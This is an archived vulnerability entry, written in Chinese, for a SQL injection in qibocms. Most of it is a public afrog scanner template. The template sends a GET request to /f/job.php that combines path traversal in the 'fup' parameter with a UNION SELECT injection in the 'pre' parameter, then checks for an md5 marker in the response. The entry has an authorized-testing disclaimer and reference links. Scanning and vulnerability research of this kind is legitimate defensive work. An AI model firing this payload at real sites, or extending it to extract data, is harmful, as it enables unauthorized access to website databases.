---
title: 'qibocms-sqli: qibocms sqli'
cve: ''
severity: 高危
type: ''
vendor: ''
product: qibocms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qibocms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/I7DjA6LL66IWfuBPytfJA9xJkBialbU72nF-0Bg6G9br3hjucS9k_ywdoA
references:
- https://s4e.io/tools/qibo-cms-sql-injection-scanner
- https://exchange.xforce.ibmcloud.com/vulnerabilities/65485
- https://www.cvedetails.com/version/657944/Qibosoft-Qibocms-v7.html
- https://nvd.nist.gov/vuln/detail/CVE-2023-27037
- https://github.com/advisories/GHSA-ccfg-9f3p-jm5r
- https://vulners.com/search/tags/qibo%20cms
- https://github.com/hpj233/qibocms
---

# qibocms-sqli: qibocms sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/I7DjA6LL66IWfuBPytfJA9xJkBialbU72nF-0Bg6G9br3hjucS9k_ywdoA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：qibocms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

qibocms sqli

## PoC

```yaml
id: qibocms-sqli

info:
  name: qibocms sqli
  author: Rexus
  severity: high
  verified: true
  description: |-
    qibocms sqli
  tags: qibocms,sqli
  created: 2023/06/07

set:
  rand: randomInt(200000000, 210000000)
rules:
  r0:
    request:
      method: GET
      path: /f/job.php?job=getzone&typeid=zone&fup=..\..\do\js&id=514125&webdb[web_open]=1&webdb[cache_time_js]=-1&pre=qb_label%20where%20lid=-1%20UNION%20SELECT%201,2,3,4,5,6,0,md5({{rand}}),9,10,11,12,13,14,15,16,17,18,19%23
    expression: response.body.bcontains(bytes(md5(string(rand))))
expression: r0()
```

独立文件：[`pocs/2025/2025_qibocms-sqli-qibocms-sqli.yaml`](../../pocs/2025/2025_qibocms-sqli-qibocms-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qibocms-sqli.yaml
- https://s4e.io/tools/qibo-cms-sql-injection-scanner
- https://exchange.xforce.ibmcloud.com/vulnerabilities/65485
- https://www.cvedetails.com/version/657944/Qibosoft-Qibocms-v7.html
- https://nvd.nist.gov/vuln/detail/CVE-2023-27037
- https://github.com/advisories/GHSA-ccfg-9f3p-jm5r
- https://vulners.com/search/tags/qibo%20cms
- https://github.com/hpj233/qibocms
